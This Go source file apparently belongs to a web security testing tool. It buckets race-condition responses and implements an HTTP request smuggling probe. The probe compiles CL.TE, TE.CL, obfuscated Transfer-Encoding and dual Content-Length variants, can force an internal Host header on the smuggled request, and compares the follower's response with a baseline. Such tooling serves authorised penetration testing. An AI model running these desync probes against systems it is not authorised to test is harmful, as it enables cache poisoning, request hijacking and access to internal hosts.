package wire

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"net/url"
	"sort"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/jepa"
)

// RaceBucket groups race responses by (status, skeleton, header_fp,
// set_cookie_names), with temporal dispersion and exemplar exchange ids.
type RaceBucket struct {
	Signature         string   `json:"signature"`
	StatusCode        int      `json:"status"`
	Skeleton          string   `json:"skeleton"`
	HeaderFP          string   `json:"header_fp"`
	SetCookieNames    []string `json:"set_cookie_names,omitempty"`
	Count             int      `json:"count"`
	DurationMinMS     int64    `json:"duration_min_ms"`
	DurationMaxMS     int64    `json:"duration_max_ms"`
	DispersionMS      int64    `json:"dispersion_ms"`
	SampleExchangeIDs []string `json:"sample_exchange_ids,omitempty"`
}

// BuildRaceBuckets groups attempts by the response signature and orders
// minority/atypical buckets first (count ascending, then signature).
func BuildRaceBuckets(attempts []RawHTTPResult) []RaceBucket {
	type acc struct {
		bucket    RaceBucket
		firstSeen bool
	}
	groups := map[string]*acc{}
	for _, a := range attempts {
		skeleton, headerFP, cookies := wireResponseShape(a)
		sig := fmt.Sprintf("%d|%s|%s|%s", a.StatusCode, skeleton, headerFP, strings.Join(cookies, ","))
		g := groups[sig]
		if g == nil {
			g = &acc{bucket: RaceBucket{
				Signature: sig, StatusCode: a.StatusCode, Skeleton: skeleton, HeaderFP: headerFP,
				SetCookieNames: cookies, DurationMinMS: a.DurationMS, DurationMaxMS: a.DurationMS,
			}}
			groups[sig] = g
		}
		g.bucket.Count++
		if !g.firstSeen || a.DurationMS < g.bucket.DurationMinMS {
			g.bucket.DurationMinMS = a.DurationMS
		}
		if !g.firstSeen || a.DurationMS > g.bucket.DurationMaxMS {
			g.bucket.DurationMaxMS = a.DurationMS
		}
		g.firstSeen = true
		if id := strings.TrimSpace(a.ExchangeID); id != "" && len(g.bucket.SampleExchangeIDs) < 3 {
			dup := false
			for _, have := range g.bucket.SampleExchangeIDs {
				if have == id {
					dup = true
					break
				}
			}
			if !dup {
				g.bucket.SampleExchangeIDs = append(g.bucket.SampleExchangeIDs, id)
			}
		}
	}
	out := make([]RaceBucket, 0, len(groups))
	for _, g := range groups {
		g.bucket.DispersionMS = g.bucket.DurationMaxMS - g.bucket.DurationMinMS
		out = append(out, g.bucket)
	}
	sort.Slice(out, func(i, j int) bool {
		if out[i].Count != out[j].Count {
			return out[i].Count < out[j].Count
		}
		if out[i].StatusCode != out[j].StatusCode {
			return out[i].StatusCode < out[j].StatusCode
		}
		return out[i].Signature < out[j].Signature
	})
	return out
}

func wireResponseShape(r RawHTTPResult) (skeleton, headerFP string, cookieNames []string) {
	mime := ""
	for _, h := range r.Headers {
		if strings.EqualFold(h.Name, "Content-Type") {
			mime = h.Value
			break
		}
	}
	headers := make([]jepa.Header, 0, len(r.Headers))
	for _, h := range r.Headers {
		headers = append(headers, jepa.Header{Name: h.Name, Value: h.Value})
	}
	sh := jepa.ShapeOf(r.StatusCode, mime, headers, wireBodyForShape(r), nil)
	return sh.Skeleton, sh.HeaderFP, setCookieNames(r.Headers)
}

const maxShapeBodyBytes = 64 << 10

// wireBodyForShape returns a bounded dechunked view for structural hashing;
// the original wire bytes stay untouched in the result for recording.
func wireBodyForShape(r RawHTTPResult) []byte {
	body := r.Body
	if len(body) > maxShapeBodyBytes {
		body = body[:maxShapeBodyBytes]
	}
	chunked := false
	for _, h := range r.Headers {
		if !strings.EqualFold(strings.TrimSpace(h.Name), "Transfer-Encoding") {
			continue
		}
		last := ""
		for _, tok := range strings.Split(h.Value, ",") {
			if v := strings.ToLower(strings.TrimSpace(tok)); v != "" {
				last = v
			}
		}
		chunked = last == "chunked"
	}
	if !chunked {
		return body
	}
	out := make([]byte, 0, len(body))
	for len(body) > 0 && len(out) < maxShapeBodyBytes {
		nl := bytes.IndexByte(body, '\n')
		if nl < 0 {
			break
		}
		lineBytes := body[:nl]
		if len(lineBytes) > 0 && lineBytes[len(lineBytes)-1] == '\r' {
			lineBytes = lineBytes[:len(lineBytes)-1]
		}
		n, err := parseChunkSize(string(lineBytes))
		if err != nil || n < 0 {
			break
		}
		body = body[nl+1:]
		if n == 0 {
			break
		}
		if int64(len(body)) < n {
			out = append(out, body...)
			break
		}
		out = append(out, body[:n]...)
		body = body[n:]
		if bytes.HasPrefix(body, []byte("\r\n")) {
			body = body[2:]
		} else if bytes.HasPrefix(body, []byte("\n")) {
			body = body[1:]
		} else {
			break
		}
	}
	if len(out) > maxShapeBodyBytes {
		out = out[:maxShapeBodyBytes]
	}
	return out
}

func setCookieNames(headers []Header) []string {
	seen := map[string]bool{}
	var out []string
	for _, h := range headers {
		if !strings.EqualFold(h.Name, "Set-Cookie") {
			continue
		}
		first := strings.TrimSpace(strings.SplitN(h.Value, ";", 2)[0])
		name, _, ok := strings.Cut(first, "=")
		if !ok {
			continue
		}
		name = strings.TrimSpace(name)
		if name == "" || seen[name] {
			continue
		}
		seen[name] = true
		out = append(out, name)
	}
	sort.Strings(out)
	return out
}

// Desync probe variants.
const (
	DesyncCLTE          = "cl_te"
	DesyncTECL          = "te_cl"
	DesyncTEObfVTab     = "te_obf_vtab"
	DesyncTEObfTab      = "te_obf_tab"
	DesyncTEObfSpaceCol = "te_obf_space_colon"
	DesyncDualCL        = "dual_cl"
)

// DefaultDesyncVariants is the bounded default set compiled by desync_probe.
var DefaultDesyncVariants = []string{
	DesyncCLTE, DesyncTECL, DesyncTEObfVTab, DesyncTEObfTab, DesyncTEObfSpaceCol, DesyncDualCL,
}

// DesyncProbeRequest describes one compiled desync probe. Carrier's URL is the
// only connected/validated target; Host headers on all three requests may name
// an internal virtual host because they do not change the pinned socket.
type DesyncProbeRequest struct {
	Carrier      RawHTTPRequest `json:"carrier"`
	Smuggled     RawHTTPRequest `json:"smuggled"`
	Follower     RawHTTPRequest `json:"follower"`
	SmuggledHost string         `json:"smuggled_host,omitempty"` // optional Host header forced on smuggled only
	Variants     []string       `json:"variants,omitempty"`
	SendCheck    func() error   `json:"-"`
}

// DesyncCompiled is the exact wire bytes compiled for one variant.
type DesyncCompiled struct {
	Variant      string
	CarrierHead  []byte
	CarrierBody  []byte
	CarrierWire  []byte
	SmuggledWire []byte
	FollowerWire []byte
	FullWire     []byte
}

// DesyncVariantResult is one compiled variant's outcome. The request/response
// fields are not serialized directly; the agent records them in traffic and
// returns the compact summary.
type DesyncVariantResult struct {
	Variant          string         `json:"variant"`
	CarrierResponse  *RawHTTPResult `json:"-"`
	SmuggledResponse *RawHTTPResult `json:"-"`
	FollowerResponse *RawHTTPResult `json:"-"`
	ResponseCount    int            `json:"response_count"`
	FollowerStatus   int            `json:"follower_status,omitempty"`
	FollowerSkeleton string         `json:"follower_skeleton,omitempty"`
	FollowerHeaderFP string         `json:"follower_header_fp,omitempty"`
	BaselineMatch    bool           `json:"baseline_match"`
	StatusChanged    bool           `json:"status_changed"`
	HeadersChanged   bool           `json:"headers_changed"`
	SkeletonChanged  bool           `json:"skeleton_changed"`
	Deviation        string         `json:"deviation,omitempty"`
	Error            string         `json:"error,omitempty"`
	TransportError   bool           `json:"-"`
}

// DesyncProbeResult is the baseline and per-variant results of one probe.
type DesyncProbeResult struct {
	Baseline RawHTTPResult         `json:"-"`
	Variants []DesyncVariantResult `json:"variants"`
}

const desyncResponseIdle = 180 * time.Millisecond

func chunkedEncode(data []byte) []byte {
	if len(data) == 0 {
		return nil
	}
	var b bytes.Buffer
	fmt.Fprintf(&b, "%x\r\n", len(data))
	b.Write(data)
	b.WriteString("\r\n")
	return b.Bytes()
}

func normalizeDesyncPart(req RawHTTPRequest, carrierBase *url.URL, role string) (RawHTTPRequest, error) {
	out := req
	out.AllowAmbiguousFraming = true
	out.AllowArbitraryHost = true
	if len(req.RawWire) > 0 {
		// Keep the raw bytes untouched, but connect to the validated carrier
		// authority: the baseline must never dial another host named only by
		// the follower.
		base := *carrierBase
		base.Path = ""
		base.RawPath = ""
		base.RawQuery = ""
		base.Fragment = ""
		base.User = nil
		out.URL = strings.TrimRight(base.String(), "/")
		return out, nil
	}
	rawURL := strings.TrimSpace(req.URL)
	if role == "carrier" {
		if rawURL == "" {
			return RawHTTPRequest{}, errors.New("desync_probe carrier url is required")
		}
		return out, nil
	}
	path := "/"
	urlHost := ""
	if rawURL != "" {
		if strings.HasPrefix(rawURL, "/") {
			path = rawURL
		} else {
			u, err := url.Parse(rawURL)
			if err != nil {
				return RawHTTPRequest{}, fmt.Errorf("desync_probe %s url: %w", role, err)
			}
			if u.User != nil {
				return RawHTTPRequest{}, fmt.Errorf("desync_probe %s url must not carry user info", role)
			}
			if u.Scheme != "" && !strings.EqualFold(u.Scheme, "http") && !strings.EqualFold(u.Scheme, "https") {
				return RawHTTPRequest{}, fmt.Errorf("desync_probe %s url must be http or https", role)
			}
			if p := u.RequestURI(); p != "" {
				path = p
			}
			urlHost = u.Host
		}
	}
	base := *carrierBase
	base.Path = ""
	base.RawPath = ""
	base.RawQuery = ""
	base.Fragment = ""
	base.User = nil
	if !strings.HasPrefix(path, "/") {
		return RawHTTPRequest{}, fmt.Errorf("desync_probe %s url must be absolute or start with /", role)
	}
	out.URL = strings.TrimRight(base.String(), "/") + path
	if urlHost != "" {
		hasHost := false
		for _, h := range out.Headers {
			if strings.EqualFold(strings.TrimSpace(h.Name), "host") {
				hasHost = true
				break
			}
		}
		if !hasHost {
			out.Headers = append([]Header{{Name: "Host", Value: urlHost}}, out.Headers...)
		}
	}
	return out, nil
}

// applyDesyncSmuggledHost forces the Host header of the smuggled request only.
// The socket stays pinned to the carrier URL; this changes routing metadata
// inside the smuggled bytes (for example a candidate internal vhost).
func applyDesyncSmuggledHost(req RawHTTPRequest, host string) (RawHTTPRequest, error) {
	host = strings.TrimSpace(host)
	if host == "" {
		return req, nil
	}
	if !validHeaderText(host) || strings.ContainsAny(host, " \t\r\n\x00/?#@") {
		return RawHTTPRequest{}, fmt.Errorf("invalid Host value %q", host)
	}
	if len(req.RawWire) > 0 {
		raw, err := rewriteRawWireHost(req.RawWire, host)
		if err != nil {
			return RawHTTPRequest{}, err
		}
		req.RawWire = raw
		return req, nil
	}
	headers := make([]Header, 0, len(req.Headers)+1)
	replaced := false
	for _, h := range req.Headers {
		if strings.EqualFold(strings.TrimSpace(h.Name), "host") {
			if !replaced {
				headers = append(headers, Header{Name: "Host", Value: host})
				replaced = true
			}
			continue
		}
		headers = append(headers, h)
	}
	if !replaced {
		headers = append([]Header{{Name: "Host", Value: host}}, headers...)
	}
	req.Headers = headers
	return req, nil
}

// rewriteRawWireHost replaces (or inserts) the Host header line in raw_wire
// while leaving every other byte and line ending untouched. A blank-line
// request-head terminator is detected in this loop (rather than through
// findHeadEnd, which only recognizes uniform line endings) so a Host override
// is never appended inside an unterminated header value and mixed custom line
// endings still work.
func rewriteRawWireHost(raw []byte, host string) ([]byte, error) {
	head, body := rawWireHeadBody(raw)
	if len(head) == 0 {
		return nil, errors.New("smuggled raw_wire has no request head for smuggled_host")
	}
	// Detect the line ending from the request line; preserve it on the Host line.
	eol := "\r\n"
	if i := bytes.IndexByte(head, '\n'); i >= 0 && (i == 0 || head[i-1] != '\r') {
		eol = "\n"
	}
	var out bytes.Buffer
	replaced, terminated := false, false
	for len(head) > 0 {
		idx := bytes.IndexByte(head, '\n')
		line := head
		next := []byte(nil)
		if idx >= 0 {
			line = head[:idx+1]
			next = head[idx+1:]
		}
		content := strings.TrimRight(string(line), "\r\n")
		ending := string(line[len(content):])
		if content == "" {
			if !replaced && out.Len() > 0 {
				out.WriteString("Host: " + host + eol)
				replaced = true
			}
			// Stop at the first blank line: any bytes after it belong to the
			// request body (or a splitter edge case) and must stay verbatim.
			out.Write(line)
			out.Write(next)
			terminated = true
			head = nil
			break
		}
		if name, _, ok := strings.Cut(content, ":"); ok && strings.EqualFold(strings.TrimSpace(name), "host") {
			if !replaced {
				out.WriteString("Host: " + host + ending)
				replaced = true
			}
			head = next
			continue
		}
		out.Write(line)
		head = next
	}
	if !terminated {
		return nil, errors.New("smuggled raw_wire request head has no blank line terminator for smuggled_host")
	}
	if !replaced {
		return nil, errors.New("smuggled raw_wire has no request head for smuggled_host")
	}
	out.Write(body)
	return out.Bytes(), nil
}

func cloneCarrierForVariant(carrier RawHTTPRequest, base *url.URL, headers []Header, body []byte) (RawHTTPRequest, []byte, []byte, targetInfo, error) {
	out := carrier
	out.Headers = headers
	out.Body = body
	out.AllowAmbiguousFraming = true
	out.AllowArbitraryHost = true
	out.URL = base.String()
	head, bodyOut, ti, err := out.BuildRequest()
	if err != nil {
		return RawHTTPRequest{}, nil, nil, targetInfo{}, err
	}
	return out, head, bodyOut, ti, nil
}

func baseCarrierHeaders(carrier RawHTTPRequest) []Header {
	out := make([]Header, 0, len(carrier.Headers)+4)
	for _, h := range carrier.Headers {
		name := strings.ToLower(strings.TrimSpace(h.Name))
		if name == "content-length" || name == "transfer-encoding" || name == "connection" {
			continue
		}
		out = append(out, h)
	}
	return out
}

func withFramingHeaders(headers []Header, cl []string, te Header) []Header {
	out := append([]Header(nil), headers...)
	for _, v := range cl {
		out = append(out, Header{Name: "Content-Length", Value: v})
	}
	if te.Name != "" {
		out = append(out, te)
	}
	out = append(out, Header{Name: "Connection", Value: "keep-alive"})
	return out
}

// CompileDesyncProbe validates and compiles the requested variants without
// dialing. Variants default to DefaultDesyncVariants.
func CompileDesyncProbe(req DesyncProbeRequest) ([]DesyncCompiled, error) {
	if len(req.Variants) > len(DefaultDesyncVariants) {
		return nil, fmt.Errorf("desync_probe variants count %d exceeds maximum %d", len(req.Variants), len(DefaultDesyncVariants))
	}
	if len(req.Carrier.RawWire) > 0 {
		return nil, errors.New("desync_probe carrier must not set raw_wire")
	}
	carrierTI, carrierURL, err := parseRequestURL(req.Carrier.URL)
	if err != nil {
		return nil, fmt.Errorf("desync_probe carrier: %w", err)
	}
	_ = carrierTI
	carrier, err := normalizeDesyncPart(req.Carrier, carrierURL, "carrier")
	if err != nil {
		return nil, err
	}
	smuggled, err := normalizeDesyncPart(req.Smuggled, carrierURL, "smuggled")
	if err != nil {
		return nil, err
	}
	if smuggled, err = applyDesyncSmuggledHost(smuggled, req.SmuggledHost); err != nil {
		return nil, fmt.Errorf("desync_probe smuggled_host: %w", err)
	}
	follower, err := normalizeDesyncPart(req.Follower, carrierURL, "follower")
	if err != nil {
		return nil, err
	}
	smuggledHead, smuggledBody, _, err := smuggled.BuildRequest()
	if err != nil {
		return nil, fmt.Errorf("desync_probe smuggled: %w", err)
	}
	smuggledWire := append(append([]byte(nil), smuggledHead...), smuggledBody...)
	followerHead, followerBody, _, err := follower.BuildRequest()
	if err != nil {
		return nil, fmt.Errorf("desync_probe follower: %w", err)
	}
	followerWire := append(append([]byte(nil), followerHead...), followerBody...)
	smuggledMethod := requestMethodForWire(smuggled, smuggledHead)
	followerMethod := requestMethodForWire(follower, followerHead)
	if strings.EqualFold(smuggledMethod, "HEAD") != strings.EqualFold(followerMethod, "HEAD") {
		return nil, errors.New("desync_probe smuggled and follower must both be HEAD or both be non-HEAD")
	}
	variants := req.Variants
	if len(variants) == 0 {
		variants = append([]string(nil), DefaultDesyncVariants...)
	}
	allowed := map[string]bool{}
	for _, v := range DefaultDesyncVariants {
		allowed[v] = true
	}
	seen := map[string]bool{}
	compiled := make([]DesyncCompiled, 0, len(variants))
	baseHeaders := baseCarrierHeaders(carrier)
	for _, variant := range variants {
		variant = strings.TrimSpace(variant)
		if !allowed[variant] {
			return nil, fmt.Errorf("desync_probe unknown variant %q", variant)
		}
		if seen[variant] {
			continue
		}
		seen[variant] = true
		var body []byte
		var headers []Header
		switch variant {
		case DesyncCLTE, DesyncTEObfVTab, DesyncTEObfTab, DesyncTEObfSpaceCol:
			body = append(chunkedEncode(carrier.Body), []byte("0\r\n\r\n")...)
			body = append(body, smuggledWire...)
			te := Header{Name: "Transfer-Encoding", Value: "chunked"}
			switch variant {
			case DesyncTEObfVTab:
				te.Name = "Transfer-Encoding\x0b"
			case DesyncTEObfTab:
				te.Name = "Transfer-Encoding\t"
			case DesyncTEObfSpaceCol:
				te.Name = "Transfer-Encoding "
			}
			headers = withFramingHeaders(baseHeaders, []string{strconv.Itoa(len(body))}, te)
		case DesyncTECL:
			chunkData := append(append([]byte(nil), carrier.Body...), smuggledWire...)
			body = append(chunkedEncode(chunkData), []byte("0\r\n\r\n")...)
			chunkLine := fmt.Sprintf("%x\r\n", len(chunkData))
			headers = withFramingHeaders(baseHeaders, []string{strconv.Itoa(len(chunkLine))}, Header{Name: "Transfer-Encoding", Value: "chunked"})
		case DesyncDualCL:
			body = append(append([]byte(nil), carrier.Body...), smuggledWire...)
			headers = withFramingHeaders(baseHeaders, []string{strconv.Itoa(len(carrier.Body)), strconv.Itoa(len(body))}, Header{})
		default:
			return nil, fmt.Errorf("desync_probe unknown variant %q", variant)
		}
		outCarrier, head, bodyOut, _, err := cloneCarrierForVariant(carrier, carrierURL, headers, body)
		if err != nil {
			return nil, fmt.Errorf("desync_probe %s: %w", variant, err)
		}
		_ = outCarrier
		carrierWire := append(append([]byte(nil), head...), bodyOut...)
		full := append(append([]byte(nil), carrierWire...), followerWire...)
		compiled = append(compiled, DesyncCompiled{
			Variant: variant, CarrierHead: head, CarrierBody: bodyOut, CarrierWire: carrierWire,
			SmuggledWire: smuggledWire, FollowerWire: followerWire, FullWire: full,
		})
	}
	if len(compiled) == 0 {
		return nil, errors.New("desync_probe requested no variants")
	}
	return compiled, nil
}

func desyncResponseHeaders(r RawHTTPResult) []Header {
	out := make([]Header, 0, len(r.Headers))
	for _, h := range r.Headers {
		switch strings.ToLower(strings.TrimSpace(h.Name)) {
		case "date", "connection", "keep-alive", "proxy-connection":
			continue
		}
		out = append(out, h)
	}
	sort.SliceStable(out, func(i, j int) bool {
		if !strings.EqualFold(out[i].Name, out[j].Name) {
			return strings.ToLower(out[i].Name) < strings.ToLower(out[j].Name)
		}
		return out[i].Value < out[j].Value
	})
	return out
}

func desyncHeadersEqual(a, b RawHTTPResult) bool {
	ah, bh := desyncResponseHeaders(a), desyncResponseHeaders(b)
	if len(ah) != len(bh) {
		return false
	}
	for i := range ah {
		if !strings.EqualFold(ah[i].Name, bh[i].Name) || ah[i].Value != bh[i].Value {
			return false
		}
	}
	return true
}

func readDesyncResponses(conn net.Conn, methods []string, deadline time.Time) ([]RawHTTPResult, error) {
	rr := newRawResponseReader(conn)
	var out []RawHTTPResult
	for i := 0; i < 3; i++ {
		method := ""
		if i < len(methods) {
			method = methods[i]
		}
		if i < 2 {
			_ = conn.SetReadDeadline(deadline)
		} else {
			idle := time.Now().Add(desyncResponseIdle)
			if idle.After(deadline) {
				idle = deadline
			}
			_ = conn.SetReadDeadline(idle)
		}
		res, err := rr.next(method)
		if err != nil {
			if len(res.ResponseHead) > 0 && res.StatusCode > 0 {
				res.Error = err.Error()
				res.Truncated = true
				out = append(out, res)
			}
			if i == 0 {
				return out, err
			}
			if errors.Is(err, io.EOF) {
				break
			}
			if i == 2 && isTimeout(err) && len(res.ResponseHead) == 0 {
				break
			}
			return out, err
		}
		out = append(out, res)
		if res.Truncated {
			break
		}
		closeConn := false
		for _, h := range res.Headers {
			if strings.EqualFold(strings.TrimSpace(h.Name), "Connection") && strings.Contains(strings.ToLower(h.Value), "close") {
				closeConn = true
			}
		}
		if closeConn || len(out) >= 3 {
			break
		}
	}
	return out, nil
}

func setDesyncRequestBytes(r *RawHTTPResult, wireBytes []byte) {
	if r == nil || len(wireBytes) == 0 {
		return
	}
	head, body := rawWireHeadBody(wireBytes)
	r.RequestHead = head
	r.RequestBody = body
}

// DesyncProbe runs the baseline follower request on a clean connection and then
// each compiled variant on its own connection, reading every response the
// server emits and comparing the follower response with the baseline.
func DesyncProbe(ctx context.Context, req DesyncProbeRequest, dial DialContext) (DesyncProbeResult, error) {
	compiled, err := CompileDesyncProbe(req)
	if err != nil {
		return DesyncProbeResult{}, err
	}
	carrierTI, carrierURL, err := parseRequestURL(req.Carrier.URL)
	if err != nil {
		return DesyncProbeResult{}, WrapLocalError(err)
	}
	follower, err := normalizeDesyncPart(req.Follower, carrierURL, "follower")
	if err != nil {
		return DesyncProbeResult{}, WrapLocalError(err)
	}
	// Baseline: follower alone on a clean connection. Keep a partial baseline
	// result on read error so the caller can still record the exchange.
	baselineReq := follower
	baselineReq.SendCheck = combinedSendChecks(req.SendCheck, []RawHTTPRequest{follower})
	baseline, err := DoRawHTTP(ctx, baselineReq, dial)
	if err != nil {
		return DesyncProbeResult{Baseline: baseline}, err
	}
	baseSkeleton, _, _ := wireResponseShape(baseline)
	out := DesyncProbeResult{Baseline: baseline}
	smuggled, _ := normalizeDesyncPart(req.Smuggled, carrierURL, "smuggled")
	smuggled, _ = applyDesyncSmuggledHost(smuggled, req.SmuggledHost)
	carrierNorm, _ := normalizeDesyncPart(req.Carrier, carrierURL, "carrier")
	checkAll := combinedSendChecks(req.SendCheck, []RawHTTPRequest{carrierNorm, smuggled, follower})
	carrierMethod := requestMethodForWire(carrierNorm, compiled[0].CarrierHead)
	followerMethod := requestMethodForWire(follower, compiled[0].FollowerWire)
	_ = carrierTI
	for _, c := range compiled {
		vr := DesyncVariantResult{Variant: c.Variant}
		start := time.Now()
		deadline := requestDeadline(ctx, carrierNorm, start)
		conn, derr := dialRawWithDeadline(ctx, carrierNorm, carrierTI, dial, deadline, "http/1.1")
		if derr != nil {
			vr.Error = derr.Error()
			vr.TransportError = !IsLocalError(derr)
			out.Variants = append(out.Variants, vr)
			continue
		}
		sendCheckFailed := false
		func() {
			graceful := true
			stopCancel := interruptConnOnCancel(ctx, conn)
			defer func() {
				stopCancel()
				if graceful {
					_ = conn.Close()
				} else {
					abortConn(conn)
				}
			}()
			_ = conn.SetWriteDeadline(deadline)
			if err := runSendCheck(checkAll); err != nil {
				graceful = false
				sendCheckFailed = true
				vr.Error = err.Error()
				return
			}
			if _, werr := writeAllCount(conn, c.FullWire); werr != nil {
				graceful = false
				vr.Error = fmt.Sprintf("desync write: %v", werr)
				vr.TransportError = true
				return
			}
			responses, rerr := readDesyncResponses(conn, []string{carrierMethod, followerMethod, followerMethod}, deadline)
			if rerr != nil {
				graceful = false
				vr.Error = rerr.Error()
				lastHadHead := len(responses) > 0 && responses[len(responses)-1].Error != ""
				if !lastHadHead {
					vr.TransportError = !IsLocalError(rerr)
				}
			}
			for i := range responses {
				if responses[i].Truncated {
					graceful = false
				}
			}
			nowMS := time.Since(start).Milliseconds()
			for i := range responses {
				responses[i].DurationMS = nowMS
			}
			vr.ResponseCount = len(responses)
			switch len(responses) {
			case 0:
				graceful = false
			case 1:
				carrierRes := responses[0]
				setDesyncRequestBytes(&carrierRes, c.CarrierWire)
				vr.CarrierResponse = &carrierRes
			case 2:
				carrierRes := responses[0]
				setDesyncRequestBytes(&carrierRes, c.CarrierWire)
				vr.CarrierResponse = &carrierRes
				followerRes := responses[1]
				setDesyncRequestBytes(&followerRes, c.FollowerWire)
				vr.FollowerResponse = &followerRes
			default:
				carrierRes := responses[0]
				setDesyncRequestBytes(&carrierRes, c.CarrierWire)
				vr.CarrierResponse = &carrierRes
				smuggledRes := responses[1]
				setDesyncRequestBytes(&smuggledRes, c.SmuggledWire)
				vr.SmuggledResponse = &smuggledRes
				followerRes := responses[2]
				setDesyncRequestBytes(&followerRes, c.FollowerWire)
				vr.FollowerResponse = &followerRes
			}
		}()
		if sendCheckFailed {
			out.Variants = append(out.Variants, vr)
			break
		}
		if vr.FollowerResponse == nil {
			vr.StatusChanged, vr.HeadersChanged, vr.SkeletonChanged = true, true, true
			vr.Deviation = fmt.Sprintf("missing follower response (got %d response(s))", vr.ResponseCount)
			out.Variants = append(out.Variants, vr)
			continue
		}
		f := *vr.FollowerResponse
		fSkeleton, fHeaderFP, _ := wireResponseShape(f)
		vr.FollowerStatus = f.StatusCode
		vr.FollowerSkeleton = fSkeleton
		vr.FollowerHeaderFP = fHeaderFP
		vr.StatusChanged = f.StatusCode != baseline.StatusCode
		vr.HeadersChanged = !desyncHeadersEqual(baseline, f)
		vr.SkeletonChanged = fSkeleton != baseSkeleton
		vr.BaselineMatch = !vr.StatusChanged && !vr.HeadersChanged && !vr.SkeletonChanged
		if !vr.BaselineMatch {
			var parts []string
			if vr.StatusChanged {
				parts = append(parts, fmt.Sprintf("status %d != baseline %d", f.StatusCode, baseline.StatusCode))
			}
			if vr.HeadersChanged {
				parts = append(parts, "headers changed")
			}
			if vr.SkeletonChanged {
				parts = append(parts, "skeleton changed")
			}
			vr.Deviation = "follower differs from baseline: " + strings.Join(parts, ", ")
		}
		out.Variants = append(out.Variants, vr)
	}
	return out, nil
}
